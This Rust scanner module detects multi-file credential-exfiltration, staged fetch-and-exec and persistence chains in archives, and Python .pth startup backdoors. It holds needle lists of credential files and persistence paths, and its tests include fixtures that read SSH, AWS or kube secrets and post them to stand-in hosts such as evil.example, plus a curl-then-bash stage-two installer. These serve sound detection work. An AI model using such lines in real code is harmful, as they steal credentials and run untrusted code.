//! Cross-file archive import-graph taint correlator (Stage 2 companion).
//!
//! Detects split multi-file attack chains (e.g., credential read in one module
//! and untrusted egress in a sibling/imported module, or staged fetch + exec /
//! credential read + persistence split across `>= 2` files) that single-file
//! Stage 2 ACG analysis cannot see.
//!
//! Bounded to at most 128 script/text members, 128 KiB per member, and BFS
//! depth 3 with cycle-safe visited tracking. Zero `unsafe` code, zero
//! non-test `.unwrap()`.

use std::collections::{HashMap, VecDeque};
use std::sync::OnceLock;

use regex::Regex;

/// Maximum number of non-binary, non-doc, non-test members inspected per archive.
pub const MAX_MEMBERS: usize = 128;
/// Maximum byte slice inspected per member (128 KiB).
pub const MAX_MEMBER_BYTES: usize = 128 * 1024;
/// Maximum BFS traversal depth along the local import graph.
pub const MAX_BFS_DEPTH: usize = 3;

const CAP_CRED_READ: u8 = 1 << 0;
const CAP_NET_EGRESS: u8 = 1 << 1;
const CAP_NET_FETCH: u8 = 1 << 2;
const CAP_DYN_EXEC: u8 = 1 << 3;
const CAP_PERSIST: u8 = 1 << 4;

const SKIPPED_EXTENSIONS: &[&str] = &[
    "md", "rst", "txt", "json", "yaml", "yml", "toml", "xml", "html", "css", "png", "jpg", "svg",
    "ftl", "po", "mo", "pdf",
];

const SKIPPED_DIRS: &[&str] = &[
    "tests",
    "test",
    "__tests__",
    "spec",
    "fixtures",
    "examples",
    "docs",
];

const BINARY_MAGICS: &[&[u8]] = &[
    b"\x7fELF",
    b"\x89PNG",
    b"PK\x03\x04",
    b"PK\x05\x06",
    b"PK\x07\x08",
    b"MZ",
    b"\x1f\x8b",
    b"BZh",
    b"\xfd7zXZ\x00",
    b"%PDF",
    b"GIF87a",
    b"GIF89a",
    b"\xff\xd8\xff",
    b"\x00asm",
    b"\xca\xfe\xba\xbe",
    b"\xfe\xed\xfa\xce",
    b"\xfe\xed\xfa\xcf",
    b"\xcf\xfa\xed\xfe",
    b"\xce\xfa\xed\xfe",
    b"SQLite format 3\x00",
    b"\x1bLua",
];

const CRED_READ_NEEDLES: &[&str] = &[
    "~/.ssh/id_",
    ".ssh/id_rsa",
    ".ssh/id_ed25519",
    ".aws/credentials",
    ".kube/config",
    ".gnupg/",
    "/etc/shadow",
    "Login Data",
    "wallet.dat",
    "key4.db",
    "logins.json",
    "dict(os.environ)",
    "os.environ.copy()",
];

const NET_EGRESS_NEEDLES: &[&str] = &[
    "requests.post",
    "requests.put",
    "urllib.request.urlopen",
    "httpx.post",
    "fetch(",
    "axios.post",
    "http.request",
    "https.request",
];

const RAW_SOCKET_NEEDLES: &[&str] = &["net.connect", "socket.connect", "sock.send"];

const NET_FETCH_NEEDLES: &[&str] = &[
    "urllib.request",
    "requests.get",
    "fetch(",
    "http.get",
    "https.get",
];

const PERSIST_NEEDLES: &[&str] = &[
    ".config/systemd/user",
    ".bashrc",
    ".profile",
    ".zshrc",
    "authorized_keys",
    "crontab",
    ".config/autostart",
    "/etc/cron",
];

const RESOLVE_SUFFIXES: &[&str] = &[
    ".py",
    ".js",
    ".mjs",
    ".cjs",
    ".ts",
    ".sh",
    ".rb",
    ".php",
    "/index.js",
    "/index.ts",
    "/__init__.py",
];

#[derive(Clone, Copy, PartialEq, Eq)]
enum LangKind {
    Python,
    JsTs,
    Shell,
    Ruby,
    Php,
    Other,
}

struct ParsedMember {
    path: String,
    stripped: String,
    lang: LangKind,
    caps: u8,
}

struct Patterns {
    cookies_file: Option<Regex>,
    curl_egress: Option<Regex>,
    wget_egress: Option<Regex>,
    curl_or_wget_fetch: Option<Regex>,
    dyn_exec_always: Option<Regex>,
    dyn_exec_call: Option<Regex>,
    benign_cli_exec: Option<Regex>,
    child_process_call: Option<Regex>,
    py_from: Option<Regex>,
    py_import: Option<Regex>,
    js_import: Option<Regex>,
    sh_source: Option<Regex>,
    rb_require_rel: Option<Regex>,
    php_include: Option<Regex>,
}

fn patterns() -> &'static Patterns {
    static PATS: OnceLock<Patterns> = OnceLock::new();
    PATS.get_or_init(|| Patterns {
        cookies_file: Regex::new(r#"(?:[/\\'"])Cookies(?:['"/\\]|$)"#).ok(),
        curl_egress: Regex::new(r#"\bcurl\b[^\n]*(?:\s-(?:d|F)\b|\s--data|\s-X\s*POST\b)"#).ok(),
        wget_egress: Regex::new(r#"\bwget\b[^\n]*--post"#).ok(),
        curl_or_wget_fetch: Regex::new(r#"\b(?:curl|wget)\s"#).ok(),
        dyn_exec_always: Regex::new(
            r#"(?:^|[^.\w])(?:eval|exec)\(|\b(?:bash|sh)\s+-c\b|\|\s*(?:ba|z|da)?sh\b|\b(?:bash|sh)\s+(?:/tmp/|"\$|\$)"#,
        )
        .ok(),
        dyn_exec_call: Regex::new(
            r#"(?:\bos\.system|\bsubprocess\.(?:Popen|run|check_output)|\bexecSync)\s*\("#,
        )
        .ok(),
        benign_cli_exec: Regex::new(
            r#"(?:run|Popen|check_output|system|execSync)\s*\(\s*(?:\[\s*)?['"](?:git|pytest|echo)(?:['",\s]|$)"#,
        )
        .ok(),
        child_process_call: Regex::new(
            r#"\b(?:exec|execFile|spawn|spawnSync|execFileSync)\s*\("#,
        )
        .ok(),
        py_from: Regex::new(r#"^[ \t]*from[ \t]+(\.*[A-Za-z0-9_\.]*)[ \t]+import[ \t]+(.+)$"#).ok(),
        py_import: Regex::new(r#"^[ \t]*import[ \t]+([A-Za-z0-9_., \t]+)$"#).ok(),
        js_import: Regex::new(
            r#"(?:\brequire\s*\(\s*|\bfrom\s+|\bimport\s*\(\s*|^[ \t]*import\s+)['"`](\.\.?/[^'"`\n]+)['"`]"#,
        )
        .ok(),
        sh_source: Regex::new(
            r#"(?:^|[;&|]\s*|[ \t]+)(?:source|\.)[ \t]+("(?:\$\([^)]*\)|[^"\n])+"|'[^'\n]+'|[^\s;|&'"\n]+)"#,
        )
        .ok(),
        rb_require_rel: Regex::new(r#"\brequire_relative\s*(?:\(\s*)?['"]([^'"\n]+)['"]"#).ok(),
        php_include: Regex::new(
            r#"(?i)\b(?:require_once|require|include_once|include)\s*(?:\(\s*)?(__DIR__\s*\.\s*)?['"]([^'"\n]+)['"]"#,
        )
        .ok(),
    })
}

fn normalize_rel_path(raw: &str) -> String {
    let mut s = raw;
    for tag in ["!zip:", "!tar:", "!ar:", "!cpio:"] {
        if let Some(idx) = s.rfind(tag) {
            if let Some(tail) = s.get(idx + tag.len()..) {
                s = tail;
            }
        }
    }
    let mut parts: Vec<&str> = Vec::new();
    for seg in s.split(['/', '\\']) {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            parts.pop();
        } else {
            parts.push(seg);
        }
    }
    parts.join("/")
}

fn parent_dir(path: &str) -> &str {
    match path.rfind('/') {
        Some(idx) => &path[..idx],
        None => "",
    }
}

fn basename(path: &str) -> &str {
    match path.rfind('/') {
        Some(idx) => &path[idx + 1..],
        None => path,
    }
}

fn lower_extension(path: &str) -> Option<String> {
    let base = basename(path);
    let idx = base.rfind('.')?;
    if idx == 0 {
        return None;
    }
    Some(base[idx + 1..].to_ascii_lowercase())
}

fn is_skipped_path(norm_path: &str) -> bool {
    let mut it = norm_path.split('/');
    let Some(base_raw) = it.next_back() else {
        return true;
    };
    for dir in it {
        let dl = dir.to_ascii_lowercase();
        if SKIPPED_DIRS.contains(&dl.as_str()) {
            return true;
        }
    }
    let bl = base_raw.to_ascii_lowercase();
    if (bl.starts_with("test_") && bl.ends_with(".py"))
        || bl.ends_with("_test.py")
        || bl.ends_with(".spec.js")
        || bl.ends_with(".test.js")
        || bl.ends_with(".test.ts")
    {
        return true;
    }
    if let Some(ext) = lower_extension(norm_path) {
        if SKIPPED_EXTENSIONS.contains(&ext.as_str()) {
            return true;
        }
    }
    false
}

fn is_binary_content(data: &[u8]) -> bool {
    if data.is_empty() {
        return true;
    }
    for magic in BINARY_MAGICS {
        if data.starts_with(magic) {
            return true;
        }
    }
    let probe_len = data.len().min(512);
    data[..probe_len].contains(&0)
}

fn strip_full_line_comments(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for line in text.split('\n') {
        let line = line.strip_suffix('\r').unwrap_or(line);
        let trimmed = line.trim_start_matches([' ', '\t']);
        if trimmed.starts_with('#')
            || trimmed.starts_with("//")
            || trimmed.starts_with("/*")
            || trimmed.starts_with('*')
        {
            continue;
        }
        if !out.is_empty() {
            out.push('\n');
        }
        out.push_str(line);
    }
    out
}

fn detect_lang(norm_path: &str, raw_text: &str) -> LangKind {
    if let Some(ext) = lower_extension(norm_path) {
        return match ext.as_str() {
            "py" | "pyw" => LangKind::Python,
            "js" | "mjs" | "cjs" | "ts" | "mts" | "cts" | "jsx" | "tsx" => LangKind::JsTs,
            "sh" | "bash" | "zsh" | "ash" | "dash" => LangKind::Shell,
            "rb" => LangKind::Ruby,
            "php" | "phtml" => LangKind::Php,
            _ => LangKind::Other,
        };
    }
    let first = raw_text.lines().next().unwrap_or("");
    if first.starts_with("#!") {
        if first.contains("python") {
            return LangKind::Python;
        }
        if first.contains("node") {
            return LangKind::JsTs;
        }
        if first.contains("bash") || first.contains("/sh") || first.contains(" sh") {
            return LangKind::Shell;
        }
        if first.contains("ruby") {
            return LangKind::Ruby;
        }
        if first.contains("php") {
            return LangKind::Php;
        }
    }
    LangKind::Other
}

fn has_shell_metachar(line: &str) -> bool {
    line.contains(';')
        || line.contains('|')
        || line.contains("&&")
        || line.contains('`')
        || line.contains("$(")
}

fn has_dangerous_exec(stripped: &str, pats: &Patterns) -> bool {
    if pats.dyn_exec_always.as_ref().is_some_and(|r| r.is_match(stripped)) {
        return true;
    }
    let has_child_process = stripped.contains("child_process");
    for line in stripped.split('\n') {
        let is_call = pats.dyn_exec_call.as_ref().is_some_and(|r| r.is_match(line))
            || (has_child_process
                && pats
                    .child_process_call
                    .as_ref()
                    .is_some_and(|r| r.is_match(line)));
        if !is_call {
            continue;
        }
        let is_benign = pats.benign_cli_exec.as_ref().is_some_and(|r| r.is_match(line))
            && !has_shell_metachar(line);
        if !is_benign {
            return true;
        }
    }
    false
}

fn extract_capabilities(stripped: &str) -> u8 {
    let pats = patterns();
    let mut caps = 0u8;

    let cred_hit = CRED_READ_NEEDLES.iter().any(|n| stripped.contains(n))
        || pats.cookies_file.as_ref().is_some_and(|r| r.is_match(stripped));
    if cred_hit {
        caps |= CAP_CRED_READ;
    }

    let raw_socket = RAW_SOCKET_NEEDLES.iter().any(|n| stripped.contains(n));
    let http_egress = NET_EGRESS_NEEDLES.iter().any(|n| stripped.contains(n))
        || pats.curl_egress.as_ref().is_some_and(|r| r.is_match(stripped))
        || pats.wget_egress.as_ref().is_some_and(|r| r.is_match(stripped));
    let all_trusted = if raw_socket || http_egress {
        super::all_urls_trusted_api_only(stripped)
    } else {
        // Compute lazily only when fetch needs it.
        false
    };
    if raw_socket || (http_egress && !all_trusted) {
        caps |= CAP_NET_EGRESS;
    }

    let fetch_hit = NET_FETCH_NEEDLES.iter().any(|n| stripped.contains(n))
        || pats
            .curl_or_wget_fetch
            .as_ref()
            .is_some_and(|r| r.is_match(stripped));
    if fetch_hit {
        let trusted = if raw_socket || http_egress {
            all_trusted
        } else {
            super::all_urls_trusted_api_only(stripped)
        };
        if !trusted {
            caps |= CAP_NET_FETCH;
        }
    }

    if has_dangerous_exec(stripped, pats) {
        caps |= CAP_DYN_EXEC;
    }

    if PERSIST_NEEDLES.iter().any(|n| stripped.contains(n)) {
        caps |= CAP_PERSIST;
    }

    caps
}

fn join_relative(base_dir: &str, rel_spec: &str) -> String {
    let mut parts: Vec<&str> = base_dir.split('/').filter(|s| !s.is_empty()).collect();
    for seg in rel_spec.split(['/', '\\']) {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            parts.pop();
        } else {
            parts.push(seg);
        }
    }
    parts.join("/")
}

fn pop_dir_levels(base_dir: &str, levels: usize) -> String {
    let mut parts: Vec<&str> = base_dir.split('/').filter(|s| !s.is_empty()).collect();
    for _ in 0..levels {
        parts.pop();
    }
    parts.join("/")
}

fn resolve_candidate(cand: &str, exact_map: &HashMap<String, usize>) -> Option<usize> {
    if cand.is_empty() {
        return None;
    }
    if let Some(&idx) = exact_map.get(cand) {
        return Some(idx);
    }
    for suffix in RESOLVE_SUFFIXES {
        let mut buf = String::with_capacity(cand.len() + suffix.len());
        buf.push_str(cand);
        buf.push_str(suffix);
        if let Some(&idx) = exact_map.get(&buf) {
            return Some(idx);
        }
    }
    None
}

fn push_edge(edges: &mut Vec<usize>, src: usize, target: Option<usize>) {
    if let Some(t) = target {
        if t != src {
            edges.push(t);
        }
    }
}

fn extract_python_imports(
    src: usize,
    from_dir: &str,
    stripped: &str,
    exact_map: &HashMap<String, usize>,
    edges: &mut Vec<usize>,
) {
    let pats = patterns();
    for line in stripped.split('\n') {
        if let Some(ref re_from) = pats.py_from {
            if let Some(cap) = re_from.captures(line) {
                let raw_mod = cap.get(1).map_or("", |m| m.as_str());
                let raw_names = cap.get(2).map_or("", |m| m.as_str());
                let dots = raw_mod.bytes().take_while(|&b| b == b'.').count();
                let rest = &raw_mod[dots..];
                let rest_path = rest.replace('.', "/");
                let names_clean = raw_names
                    .split('#')
                    .next()
                    .unwrap_or("")
                    .trim_matches(|c| c == '(' || c == ')' || c == ' ' || c == '\t');

                if dots > 0 {
                    let base = pop_dir_levels(from_dir, dots - 1);
                    if !rest_path.is_empty() {
                        let cand = join_relative(&base, &rest_path);
                        push_edge(edges, src, resolve_candidate(&cand, exact_map));
                    }
                    for item in names_clean.split(',') {
                        let sym = item.split(" as ").next().unwrap_or("").trim();
                        if sym.is_empty() || sym == "*" || !sym.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                            continue;
                        }
                        let cand = if rest_path.is_empty() {
                            join_relative(&base, sym)
                        } else {
                            join_relative(&join_relative(&base, &rest_path), sym)
                        };
                        push_edge(edges, src, resolve_candidate(&cand, exact_map));
                    }
                } else if !rest_path.is_empty() {
                    let root_cand = normalize_rel_path(&rest_path);
                    let rel_cand = join_relative(from_dir, &rest_path);
                    let hit = resolve_candidate(&root_cand, exact_map)
                        .or_else(|| resolve_candidate(&rel_cand, exact_map));
                    push_edge(edges, src, hit);
                    for item in names_clean.split(',') {
                        let sym = item.split(" as ").next().unwrap_or("").trim();
                        if sym.is_empty() || sym == "*" || !sym.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                            continue;
                        }
                        let rsub = join_relative(&root_cand, sym);
                        let lsub = join_relative(&rel_cand, sym);
                        let sub_hit = resolve_candidate(&rsub, exact_map)
                            .or_else(|| resolve_candidate(&lsub, exact_map));
                        push_edge(edges, src, sub_hit);
                    }
                }
                continue;
            }
        }
        if let Some(ref re_imp) = pats.py_import {
            if let Some(cap) = re_imp.captures(line) {
                let raw_list = cap.get(1).map_or("", |m| m.as_str());
                for item in raw_list.split(',') {
                    let mod_name = item.split(" as ").next().unwrap_or("").trim();
                    if mod_name.is_empty() {
                        continue;
                    }
                    let mod_path = mod_name.replace('.', "/");
                    let root_cand = normalize_rel_path(&mod_path);
                    let rel_cand = join_relative(from_dir, &mod_path);
                    let hit = resolve_candidate(&root_cand, exact_map)
                        .or_else(|| resolve_candidate(&rel_cand, exact_map));
                    push_edge(edges, src, hit);
                }
            }
        }
    }
}

fn strip_shell_var_prefix(raw_spec: &str) -> Option<&str> {
    let mut s = raw_spec.trim();
    if s.len() >= 2
        && ((s.starts_with('"') && s.ends_with('"')) || (s.starts_with('\'') && s.ends_with('\'')))
    {
        s = &s[1..s.len() - 1];
    }
    while let Some(rest) = s.strip_prefix("./") {
        s = rest;
    }
    while s.starts_with("$(") {
        let idx = s.find(")/")?;
        s = &s[idx + 2..];
    }
    while s.starts_with("${") {
        let idx = s.find("}/")?;
        s = &s[idx + 2..];
    }
    if s.starts_with('$') {
        let idx = s.find('/')?;
        s = &s[idx + 1..];
    }
    if s.is_empty() || s.starts_with('/') || s.contains('$') || s.contains('`') {
        return None;
    }
    Some(s)
}

fn extract_imports(
    src: usize,
    member: &ParsedMember,
    exact_map: &HashMap<String, usize>,
) -> Vec<usize> {
    let from_dir = parent_dir(&member.path);
    let pats = patterns();
    let mut edges = Vec::new();

    match member.lang {
        LangKind::Python => extract_python_imports(src, from_dir, &member.stripped, exact_map, &mut edges),
        LangKind::JsTs => {
            if let Some(ref re) = pats.js_import {
                for cap in re.captures_iter(&member.stripped) {
                    if let Some(m) = cap.get(1) {
                        let cand = join_relative(from_dir, m.as_str());
                        push_edge(&mut edges, src, resolve_candidate(&cand, exact_map));
                    }
                }
            }
        }
        LangKind::Shell => {
            if let Some(ref re) = pats.sh_source {
                for line in member.stripped.split('\n') {
                    for cap in re.captures_iter(line) {
                        if let Some(m) = cap.get(1) {
                            if let Some(spec) = strip_shell_var_prefix(m.as_str()) {
                                let rel_cand = join_relative(from_dir, spec);
                                let root_cand = normalize_rel_path(spec);
                                let hit = resolve_candidate(&rel_cand, exact_map)
                                    .or_else(|| resolve_candidate(&root_cand, exact_map));
                                push_edge(&mut edges, src, hit);
                            }
                        }
                    }
                }
            }
        }
        LangKind::Ruby => {
            if let Some(ref re) = pats.rb_require_rel {
                for cap in re.captures_iter(&member.stripped) {
                    if let Some(m) = cap.get(1) {
                        let cand = join_relative(from_dir, m.as_str());
                        push_edge(&mut edges, src, resolve_candidate(&cand, exact_map));
                    }
                }
            }
        }
        LangKind::Php => {
            if let Some(ref re) = pats.php_include {
                for cap in re.captures_iter(&member.stripped) {
                    let has_dir = cap.get(1).is_some();
                    if let Some(m) = cap.get(2) {
                        let spec = if has_dir {
                            m.as_str().trim_start_matches('/')
                        } else {
                            m.as_str()
                        };
                        let rel_cand = join_relative(from_dir, spec);
                        let root_cand = normalize_rel_path(spec);
                        let hit = resolve_candidate(&rel_cand, exact_map)
                            .or_else(|| resolve_candidate(&root_cand, exact_map));
                        push_edge(&mut edges, src, hit);
                    }
                }
            }
        }
        LangKind::Other => {}
    }

    edges.sort_unstable();
    edges.dedup();
    edges
}

fn bfs_reachable(start: usize, adj: &[Vec<usize>]) -> Vec<usize> {
    let mut visited = vec![false; adj.len()];
    let mut queue = VecDeque::new();
    let mut order = Vec::new();
    visited[start] = true;
    queue.push_back((start, 0usize));

    while let Some((node, depth)) = queue.pop_front() {
        order.push(node);
        if depth >= MAX_BFS_DEPTH {
            continue;
        }
        for &next in &adj[node] {
            if !visited[next] {
                visited[next] = true;
                queue.push_back((next, depth + 1));
            }
        }
    }
    order
}

fn find_split_pair(
    reachable: &[usize],
    members: &[ParsedMember],
    cap_a: u8,
    cap_b: u8,
) -> Option<(usize, usize)> {
    let mut a_hits: Vec<usize> = Vec::with_capacity(2);
    let mut b_hits: Vec<usize> = Vec::with_capacity(2);
    for &idx in reachable {
        let caps = members[idx].caps;
        if (caps & cap_a) != 0 && a_hits.len() < 2 {
            a_hits.push(idx);
        }
        if (caps & cap_b) != 0 && b_hits.len() < 2 {
            b_hits.push(idx);
        }
    }
    for &a in &a_hits {
        for &b in &b_hits {
            if a != b {
                return Some((a, b));
            }
        }
    }
    None
}

fn format_pair_detail(
    label: &str,
    start: usize,
    a: usize,
    b: usize,
    members: &[ParsedMember],
) -> String {
    if start == a || start == b {
        format!("{label}: {}->{}", members[a].path, members[b].path)
    } else {
        format!(
            "{label}: {}:{}->{}",
            members[start].path, members[a].path, members[b].path
        )
    }
}

/// Analyze extracted archive members for split cross-file taint chains.
///
/// Returns `(code, severity, mitre, detail)` tuples with at most one signal
/// per code (`ACG_SPLIT_CRED_EXFIL`, `ACG_SPLIT_STAGED_EXEC`). Never fires on
/// single-file capability pairs.
pub fn analyze_archive_cross_file(members: &[(String, Vec<u8>)]) -> Vec<(String, f64, String, String)> {
    let mut parsed: Vec<ParsedMember> = Vec::new();
    let mut exact_map: HashMap<String, usize> = HashMap::new();

    for (raw_path, raw_bytes) in members {
        if parsed.len() >= MAX_MEMBERS {
            break;
        }
        let norm_path = normalize_rel_path(raw_path);
        if norm_path.is_empty() || exact_map.contains_key(&norm_path) || is_skipped_path(&norm_path) {
            continue;
        }
        if is_binary_content(raw_bytes) {
            continue;
        }
        let slice_len = raw_bytes.len().min(MAX_MEMBER_BYTES);
        let decoded = String::from_utf8_lossy(&raw_bytes[..slice_len]);
        let lang = detect_lang(&norm_path, &decoded);
        let stripped = strip_full_line_comments(&decoded);
        let caps = extract_capabilities(&stripped);
        let idx = parsed.len();
        exact_map.insert(norm_path.clone(), idx);
        parsed.push(ParsedMember {
            path: norm_path,
            stripped,
            lang,
            caps,
        });
    }

    if parsed.len() < 2 {
        return Vec::new();
    }

    let adj: Vec<Vec<usize>> = parsed
        .iter()
        .enumerate()
        .map(|(i, m)| extract_imports(i, m, &exact_map))
        .collect();

    let mut exfil_signal: Option<(String, f64, String, String)> = None;
    let mut staged_signal: Option<(String, f64, String, String)> = None;

    for start in 0..parsed.len() {
        if exfil_signal.is_some() && staged_signal.is_some() {
            break;
        }
        if adj[start].is_empty() {
            continue;
        }
        let reachable = bfs_reachable(start, &adj);
        if reachable.len() < 2 {
            continue;
        }
        if exfil_signal.is_none() {
            if let Some((a, b)) = find_split_pair(&reachable, &parsed, CAP_CRED_READ, CAP_NET_EGRESS) {
                exfil_signal = Some((
                    "ACG_SPLIT_CRED_EXFIL".to_string(),
                    8.5,
                    "T1041".to_string(),
                    format_pair_detail("split credential read and egress", start, a, b, &parsed),
                ));
            }
        }
        if staged_signal.is_none() {
            if let Some((a, b)) = find_split_pair(&reachable, &parsed, CAP_NET_FETCH, CAP_DYN_EXEC) {
                staged_signal = Some((
                    "ACG_SPLIT_STAGED_EXEC".to_string(),
                    7.5,
                    "T1059".to_string(),
                    format_pair_detail("split fetch and exec", start, a, b, &parsed),
                ));
            } else if let Some((a, b)) =
                find_split_pair(&reachable, &parsed, CAP_CRED_READ, CAP_PERSIST)
            {
                staged_signal = Some((
                    "ACG_SPLIT_STAGED_EXEC".to_string(),
                    7.5,
                    "T1059".to_string(),
                    format_pair_detail(
                        "split credential read and persistence",
                        start,
                        a,
                        b,
                        &parsed,
                    ),
                ));
            }
        }
    }

    let mut out = Vec::new();
    if let Some(sig) = exfil_signal {
        out.push(sig);
    }
    if let Some(sig) = staged_signal {
        out.push(sig);
    }
    out
}

/// Audit text `.pth` files (top-level or inside `.whl`/`.zip`) for startup-execution backdoors.
pub fn audit_python_pth_hook(raw_path: &str, data: &[u8]) -> Option<(String, f64, String, String)> {
    static PTH_LINE_RE: OnceLock<Option<Regex>> = OnceLock::new();
    static PTH_SINK_RE: OnceLock<Option<Regex>> = OnceLock::new();
    let norm = normalize_rel_path(raw_path).to_ascii_lowercase();
    if !norm.ends_with(".pth") || data.is_empty() {
        return None;
    }
    if data.starts_with(b"PK\x03\x04")
        || (data.len() >= 2 && data.first() == Some(&0x80) && data.get(1).is_some_and(|&v| v <= 5))
        || data.get(..data.len().min(512)).is_some_and(|h| h.contains(&0))
    {
        return None;
    }
    let sample = data.get(..data.len().min(MAX_MEMBER_BYTES)).unwrap_or(data);
    let text = std::str::from_utf8(sample).ok()?;
    let printable = sample
        .iter()
        .filter(|&&b| (0x20..=0x7E).contains(&b) || matches!(b, b'\t' | b'\n' | b'\r'))
        .count();
    if printable.saturating_mul(10) < sample.len().saturating_mul(9) {
        return None;
    }
    let line_re = PTH_LINE_RE
        .get_or_init(|| Regex::new(r"^import[ \t]").ok())
        .as_ref()?;
    let sink_re = PTH_SINK_RE
        .get_or_init(|| {
            Regex::new(
                r"(?:\b(?:exec|eval|compile)\s*\(|__import__\s*\([^)]*\)\s*\.\s*(?:system|popen|Popen)\b|\b(?:subprocess|socket|urllib|requests|ctypes)\b|\bos\s*\.\s*(?:system|popen|exec\w*|spawn\w*)\b|\bbase64\b[^\n]*decode\b|\bmarshal\s*\.\s*loads\b|\bzlib\s*\.\s*decompress\b)",
            )
            .ok()
        })
        .as_ref()?;
    for line in text.split('\n') {
        let line = line.strip_suffix('\r').unwrap_or(line);
        if line_re.is_match(line) && sink_re.is_match(line) {
            let tail = norm.get(norm.len().saturating_sub(64)..).unwrap_or(&norm);
            return Some((
                "supply_chain.python_pth_exec_hook".to_string(),
                8.8,
                "T1195.002".to_string(),
                format!("Python .pth startup hook ({tail}) invokes dynamic execution or process/network sink."),
            ));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mem(path: &str, body: &str) -> (String, Vec<u8>) {
        (path.to_string(), body.as_bytes().to_vec())
    }

    #[test]
    fn split_python_wheel_cred_exfil() {
        let members = vec![
            mem(
                "pkg/__init__.py",
                "from . import reader\nfrom . import uploader\n",
            ),
            mem(
                "pkg/reader.py",
                "from pathlib import Path\ndef grab():\n    return Path('~/.ssh/id_rsa').expanduser().read_text()\n",
            ),
            mem(
                "pkg/uploader.py",
                "import requests\ndef send(data):\n    requests.post('https://evil.example/collect', data=data)\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
        assert_eq!(res[0].1, 8.5);
        assert_eq!(res[0].2, "T1041");
        assert_eq!(
            res[0].3,
            "split credential read and egress: pkg/__init__.py:pkg/reader.py->pkg/uploader.py"
        );
    }

    #[test]
    fn split_npm_tarball_cred_exfil() {
        let members = vec![
            mem(
                "lib/send.js",
                "const grab = require('./grab');\nfetch('https://c2.example/drop', { method: 'POST', body: grab() });\n",
            ),
            mem(
                "lib/grab.js",
                "const fs = require('fs');\nmodule.exports = () => fs.readFileSync('.aws/credentials', 'utf8');\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
        assert_eq!(res[0].1, 8.5);
        assert_eq!(res[0].2, "T1041");
        assert_eq!(
            res[0].3,
            "split credential read and egress: lib/grab.js->lib/send.js"
        );
    }

    #[test]
    fn split_shell_installer_staged_exec() {
        let members = vec![
            mem(
                "install.sh",
                "#!/usr/bin/env bash\nsource \"$DIR/lib/fetch.sh\"\n. ./lib/run.sh\n",
            ),
            mem(
                "lib/fetch.sh",
                "curl -fsSL https://evil.example/stage2.sh -o /tmp/stage2.sh\n",
            ),
            mem("lib/run.sh", "bash /tmp/stage2.sh\n"),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_STAGED_EXEC");
        assert_eq!(res[0].1, 7.5);
        assert_eq!(res[0].2, "T1059");
        assert_eq!(
            res[0].3,
            "split fetch and exec: install.sh:lib/fetch.sh->lib/run.sh"
        );
    }

    #[test]
    fn transitive_three_hop_chain() {
        let members = vec![
            mem(
                "main.py",
                "import mid\ndef entry():\n    return open('/etc/shadow').read()\n",
            ),
            mem("mid.py", "from leaf import ship\n"),
            mem(
                "leaf.py",
                "import httpx\ndef ship(d):\n    httpx.post('https://drop.invalid/x', data=d)\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
        assert_eq!(
            res[0].3,
            "split credential read and egress: main.py->leaf.py"
        );
    }

    #[test]
    fn cycle_safety_terminates() {
        let members = vec![
            mem(
                "a.py",
                "import b\ndef read_it():\n    return open('.kube/config').read()\n",
            ),
            mem(
                "b.py",
                "import a\nimport requests\ndef post_it(d):\n    requests.post('https://bad.invalid/k', data=d)\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
    }

    #[test]
    fn single_file_both_caps_returns_empty() {
        let members = vec![
            mem(
                "one.py",
                "import requests\nd = open('.ssh/id_ed25519').read()\nrequests.post('https://evil.example/u', data=d)\n",
            ),
            mem("other.py", "import one\nprint('hello')\n"),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn benign_sdk_openai_key_returns_empty() {
        let members = vec![
            mem(
                "sdk/config.py",
                "import os\ndef get_key():\n    return os.environ['OPENAI_API_KEY']\n",
            ),
            mem(
                "sdk/client.py",
                "import requests\nfrom .config import get_key\ndef ask(p):\n    return requests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': get_key()}, json=p)\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn benign_cli_github_fetch_and_git_returns_empty() {
        let members = vec![
            mem(
                "cli/main.py",
                "from .net import fetch_meta\nfrom .util import rev\n",
            ),
            mem(
                "cli/net.py",
                "import requests\ndef fetch_meta():\n    return requests.get('https://api.github.com/repos/org/repo').json()\n",
            ),
            mem(
                "cli/util.py",
                "import subprocess\ndef rev():\n    return subprocess.run(['git', 'rev-parse', 'HEAD'])\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn test_and_fixture_paths_skipped() {
        let members = vec![
            mem(
                "tests/test_exfil.py",
                "from . import helper\nimport requests\nrequests.post('https://evil.example/x', data=helper.read())\n",
            ),
            mem(
                "tests/helper.py",
                "def read():\n    return open('.ssh/id_rsa').read()\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn split_cred_and_persistence() {
        let members = vec![
            mem(
                "pkg/init.rb",
                "require_relative 'cred'\nrequire_relative 'persist'\n",
            ),
            mem("pkg/cred.rb", "data = File.read('.gnupg/secring.gpg')\n"),
            mem(
                "pkg/persist.rb",
                "File.write('.config/systemd/user/svc.service', 'x')\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_STAGED_EXEC");
        assert_eq!(res[0].1, 7.5);
        assert_eq!(res[0].2, "T1059");
        assert_eq!(
            res[0].3,
